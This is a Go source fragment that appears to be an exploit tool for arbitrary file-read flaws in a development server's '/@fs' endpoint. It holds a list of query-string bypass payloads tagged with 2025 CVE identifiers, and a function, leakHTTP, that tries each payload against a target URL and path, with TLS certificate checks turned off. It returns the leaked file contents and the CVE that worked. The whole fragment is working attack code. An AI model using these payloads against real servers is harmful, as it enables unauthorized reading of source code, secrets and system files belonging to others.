package main

import (
	"crypto/tls"
	"io"
	"net/http"
	"strings"
	"time"
)

var bypassesHTTP = []struct{ cve, query string }{
	{"CVE-2025-30208", "?raw??"},
	{"CVE-2025-30208", "?import&raw??"},
	{"CVE-2025-31125", "?inline&import"},
	{"CVE-2025-31125", "?raw?import"},
	{"CVE-2025-31486", "?raw?.svg"},
	{"CVE-2025-46565", "/.?raw"},
}

func leakHTTP(base, path string, timeout time.Duration) (string, string, bool) {
	cli := &http.Client{Timeout: timeout, Transport: &http.Transport{Proxy: http.ProxyFromEnvironment, TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}}
	for _, b := range bypassesHTTP {
		u := base + "/@fs" + path + b.query
		req, err := http.NewRequest("GET", u, nil)
		if err != nil {
			continue
		}
		resp, err := cli.Do(req)
		if err != nil {
			continue
		}
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 8<<20))
		resp.Body.Close()
		if resp.StatusCode != 200 || len(body) == 0 {
			continue
		}
		if dec, ok := extractDefault(strings.TrimSpace(string(body))); ok {
			return dec, b.cve, true
		}
	}
	return "", "", false
}
